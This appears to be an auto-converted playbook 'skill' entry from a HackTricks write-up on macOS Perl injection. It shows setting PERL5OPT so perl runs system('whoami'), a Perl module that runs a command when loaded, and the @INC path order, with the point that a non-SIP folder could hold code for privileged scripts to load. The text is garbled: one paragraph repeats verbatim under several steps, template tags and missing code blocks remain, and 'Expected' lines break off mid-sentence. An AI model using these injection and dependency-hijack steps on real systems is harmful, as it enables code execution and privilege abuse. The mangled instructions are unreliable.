---
id: challenge-macos-perl-applications-injection-fc19b6
name: macOS Perl Applications Injection
description: Using the env variable PERL5OPT it's possible to make perl execute arbitrary commands.\ For example, create this script: {% code title="test.pl" %} Now export the env variable and execute the perl script: Another option is to create a Perl module (e.g. /tmp/pmod.pm): {% code title="/tmp/pmod.pm" %} And then use the env variables:
category: misc
triggers: [macos perl applications injection, general, unknown, macos, perl, applications, injection]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-dea23f048c98
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS Perl Applications Injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-dea23f048c98.json` (`TECH-21B6337057F3EFB3`)
**Source validation:** `imported`

## When to use

- macOS Perl Applications Injection
- general
- Unknown

## Steps

### 1. Via `PERL5OPT` & `PERL5LIB` env variable

Using the env variable PERL5OPT it's possible to make perl execute arbitrary commands.\ For example, create this script: {% code title="test.pl" %} Now export the env variable and execute the perl script: Another option is to create a Perl module (e.g. /tmp/pmod.pm): {% code title="/tmp/pmod.pm" %} And then use the env variables:

```bash
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

### 2. Via `PERL5OPT` & `PERL5LIB` env variable (command 2)

Using the env variable PERL5OPT it's possible to make perl execute arbitrary commands.\ For example, create this script: {% code title="test.pl" %} Now export the env variable and execute the perl script: Another option is to create a Perl module (e.g. /tmp/pmod.pm): {% code title="/tmp/pmod.pm" %} And then use the env variables:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

### 3. Via `PERL5OPT` & `PERL5LIB` env variable (command 3)

Using the env variable PERL5OPT it's possible to make perl execute arbitrary commands.\ For example, create this script: {% code title="test.pl" %} Now export the env variable and execute the perl script: Another option is to create a Perl module (e.g. /tmp/pmod.pm): {% code title="/tmp/pmod.pm" %} And then use the env variables:

```bash
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

### 4. Via dependencies

It's possible to list the dependencies folder order of Perl running: Which will return something like: Some of the returned folders doesn't even exist, however, /Library/Perl/5.30 does exist, it's not protected by SIP and it's before the folders protected by SIP. Therefore, someone could abuse that folder to add script dependencies in there so a high privilege Perl script will load it. {% hint style="warning" %} However, note that you need to be root to write in that folder and nowadays you will

```bash
perl -e 'print join("\n", @INC)'
```

**Expected:** return something like: Some of the returned folders doesn't even exist, however, /Library/Perl/5.

### 5. Via dependencies (command 2)

It's possible to list the dependencies folder order of Perl running: Which will return something like: Some of the returned folders doesn't even exist, however, /Library/Perl/5.30 does exist, it's not protected by SIP and it's before the folders protected by SIP. Therefore, someone could abuse that folder to add script dependencies in there so a high privilege Perl script will load it. {% hint style="warning" %} However, note that you need to be root to write in that folder and nowadays you will

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

**Expected:** return something like: Some of the returned folders doesn't even exist, however, /Library/Perl/5.

## Placeholders to review

`PERL5OPT`, `INC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
